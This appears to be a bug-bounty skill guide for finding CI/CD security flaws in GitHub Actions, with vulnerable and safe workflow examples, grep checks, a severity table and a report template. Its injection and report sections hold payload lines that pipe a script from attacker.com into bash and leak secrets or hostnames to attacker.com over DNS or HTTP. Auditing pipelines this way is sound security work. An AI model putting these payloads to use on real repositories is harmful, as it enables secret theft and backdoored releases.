---
name: cicd-security
description: Use when hunting CI/CD pipeline security bugs.
---

# CI/CD SECURITY — Pipeline Attack Surface

> CI/CD pipelines are high-value targets — a single workflow injection can give you code execution on the build server, read ALL org secrets, and push backdoored releases to production.

## 0. QUICK KILL CHECKLIST

```
[ ] Run cicd_scanner.sh <owner/repo> — catch low-hanging workflow lint issues
[ ] Check for script injection: ${{ github.event.*.body/title/name }}
[ ] Find secrets referenced in env: — test if they leak in logs
[ ] Check pull_request_target with checkout of untrusted code
[ ] Look for self-hosted runners on public repos
[ ] Search for OIDC token requests without audience restriction
[ ] Check for unpinned actions (uses: owner/action@main)
[ ] Look for workflow_dispatch with no input validation
[ ] Find artifact downloads without integrity checks
[ ] Search for GITHUB_TOKEN with write permission used insecurely
```

## 1. TOOL — cicd_scanner.sh

```bash
bash bughunter/tools/cicd_scanner.sh owner/repo
bash bughunter/tools/cicd_scanner.sh "org:orgname" --limit 50 --parallel 5
bash bughunter/tools/cicd_scanner.sh owner/repo --recursive --depth 5
```

Output: `findings/<target>/cicd/scan_results.txt` + `summary.txt`. What sisakulint finds: script injection via untrusted context, unpinned actions (tag instead of SHA), `pull_request_target` misuse, dangerous patterns (`eval`, `curl | bash`), exposed secret names in `run:` blocks.

## 2. WORKFLOW INJECTION (Critical — Most Common Paid Bug)

GitHub Actions exposes PR/issue data as context variables. If injected into a `run:` block without sanitization, an attacker controls shell code.

### Vulnerable vs Safe Pattern
```yaml
# VULNERABLE — attacker controls pr.title
- name: Print PR title
  run: echo "Title: ${{ github.event.pull_request.title }}"
  # Attacker PR title: "; curl attacker.com/shell.sh | bash #"

# SAFE — pass through env var, never interpolate directly
- name: Print PR title
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $PR_TITLE"
```

### Injectable Contexts (always check these)
```
github.event.pull_request.title / body / head.ref
github.event.issue.title / body
github.event.comment.body
github.event.review.body / github.event.review_comment.body
github.event.discussion.title / body
github.head_ref                             ← alias for branch name
github.event.inputs.*                       ← workflow_dispatch inputs
```

### Detection Grep
```bash
grep -rn '\${{.*github\.event\.\(pull_request\|issue\|comment\|review\|discussion\)' .github/workflows/
grep -rn '\${{.*github\.head_ref' .github/workflows/
grep -rn '\${{.*github\.event\.inputs' .github/workflows/
```

## 3. pull_request_target MISUSE (Critical)

`pull_request_target` runs in the context of the BASE repo (has secrets) but can be tricked into checking out and running attacker code.

```yaml
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
        with:
          ref: ${{ github.event.pull_request.head.sha }}  # ← attacker code!
      - run: npm test  # runs attacker's package.json scripts
```

Detection:
```bash
grep -rn 'pull_request_target' .github/workflows/
grep -A 20 'pull_request_target' .github/workflows/*.yml | grep -E '(head\.sha|head_ref|checkout)'
```

## 4. SECRET EXFILTRATION

Secrets echoed in logs:
```bash
grep -rn 'echo.*secrets\.' .github/workflows/
grep -rn 'cat.*secrets\.' .github/workflows/
grep -rn 'env.*secrets\.' .github/workflows/ | grep -v '^#'
```

The auto-generated `GITHUB_TOKEN` can push code to branches, create releases, read all private repo content, approve PRs. Check for overly broad permissions (`contents: write`, `packages: write`, `pull-requests: write`).

PoC exfil via DNS from an injected `run:` block: `nslookup "$(printenv SECRET | md5sum | cut -c1-20).attacker.com"`.

## 5. SELF-HOSTED RUNNER POISONING

Public repos with self-hosted runners allow ANY fork to queue jobs on internal machines.

```bash
grep -rn 'self-hosted' .github/workflows/
grep -B5 'self-hosted' .github/workflows/*.yml | grep -E '(pull_request|push)'
```

Exploit path: fork public repo → open PR with malicious workflow step → job runs on internal self-hosted runner → access internal network, read instance metadata (`169.254.169.254`), exfil secrets.

## 6. OIDC TOKEN THEFT / CLOUD CREDENTIAL ABUSE

GitHub Actions can request short-lived cloud credentials via OIDC. Misconfigured trust policies allow any branch/repo to claim elevated AWS/GCP/Azure roles.

```bash
grep -rn 'id-token.*write\|configure-aws-credentials\|google-github-actions\|azure/login' .github/workflows/
```

Overly broad AWS trust (`"token.actions.githubusercontent.com:sub": "repo:org/*:*"`) → any branch in the org can assume the role. Check: what role the workflow assumes, whether the trust policy is scoped to a specific branch (`ref:refs/heads/main`), whether a fork/feature branch can trigger it, and what permissions the role has.

## 7. DEPENDENCY CONFUSION / SUPPLY CHAIN

Unpinned actions (`uses: actions/checkout@v3`) can be hijacked if the maintainer's account is compromised — pin to a commit SHA.

Dependency confusion: find internal package names → check if published on npm/PyPI → attacker publishes a higher version → build installs the public one.

## 8. BUG CLASS TABLE

| Bug | Trigger | Severity | CVSS Range |
|-----|---------|----------|-----------|
| Workflow injection via PR title | `${{ github.event.pull_request.title }}` in `run:` | Critical | 9.0–10.0 |
| `pull_request_target` + checkout | Accepts PRs from forks | Critical | 9.0–10.0 |
| Self-hosted runner on public repo | `runs-on: self-hosted` + public repo | High | 7.5–9.0 |
| OIDC trust too broad | Any-branch/any-repo claim | High | 7.5–8.5 |
| Secret in log | `echo ${{ secrets.X }}` | Medium | 5.5–7.0 |
| Unpinned action | `@main` / `@v1` tag | Low–Medium | 3.0–5.5 |
| Artifact poisoning | Unsigned artifact download + exec | Medium | 5.5–7.0 |
| `GITHUB_TOKEN` write abuse | Push to protected branch | Medium | 5.5–7.0 |
| Dependency confusion | Internal pkg not on public registry | High | 7.5–9.0 |
| `workflow_dispatch` injection | Unvalidated inputs in `run:` | Medium–High | 6.0–8.0 |

## 9. CHAINING CI/CD BUGS

- **IDOR → CI/CD secret read:** IDOR on repo settings → read CI/CD config → workflow injection to exfil referenced secrets → full org secret exfiltration.
- **XSS → GitHub token theft:** stored XSS on internal GHE → JS reads GITHUB_TOKEN → trigger workflow with malicious inputs → RCE on build infra.
- **Supply chain → production push:** unpinned `corp/internal-action@main` → compromise the action → next CI run pulls malicious code with full repo write → backdoored releases.

## 10. REPORT TEMPLATE

```markdown
## Summary
GitHub Actions workflow in `<repo>` is vulnerable to **workflow injection** via the
`github.event.pull_request.title` context variable, which is interpolated directly
into a `run:` shell block. An attacker who opens a specially crafted PR can achieve
arbitrary code execution on the build runner with full access to all repository secrets.

## Steps to Reproduce
1. Fork `<repo>`
2. Open a PR with the title: `"; curl -s attacker.com/$(cat /etc/hostname | base64 -w0 | head -c 40) #"`
3. The CI workflow runs and executes the injected command.
4. Observe DNS/HTTP callback to attacker.com with hostname (or secret payload).

## Impact
- RCE on build runner; read of all `${{ secrets.* }}` available to the workflow
- Push malicious code to repository or publish backdoored packages
- Pivot to internal network if runner is self-hosted

## Remediation
env:
  PR_TITLE: ${{ github.event.pull_request.title }}
run: echo "$PR_TITLE"

## CVSS
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H (Critical, 10.0)
```

## 11. SCOPE NOTES

- Most bug bounty programs scope **public** repos only — confirm before touching private org repos.
- Self-hosted runner attacks require a successful workflow run, which means opening a real PR — confirm the program allows this.
- Never trigger a workflow that could affect production infrastructure without explicit written permission.
- Always check `SECURITY.md` or the program policy for CI/CD-specific scope language.

## 12. TOOLS REFERENCE

| Tool | Purpose |
|------|---------|
| `sisakulint` | Lint GitHub Actions workflows for security issues |
| `trufflehog` | Find secrets leaked in git history / workflow logs |
| `gitleaks` | Scan repos for hardcoded secrets |
| `gh` CLI | Download workflow logs, list secrets, trigger runs |
| `nuclei` | CI/CD-specific templates (`-tags cicd`) |

```bash
gh run list --repo owner/repo --limit 10
gh run view <run-id> --log --repo owner/repo
gh secret list --repo owner/repo   # names only — values never shown by API
```

---
> Attribution: sumber awarexone/Agentic-Bug-Hunter @ skills/cicd-security, lisensi MIT (authorized testing only).
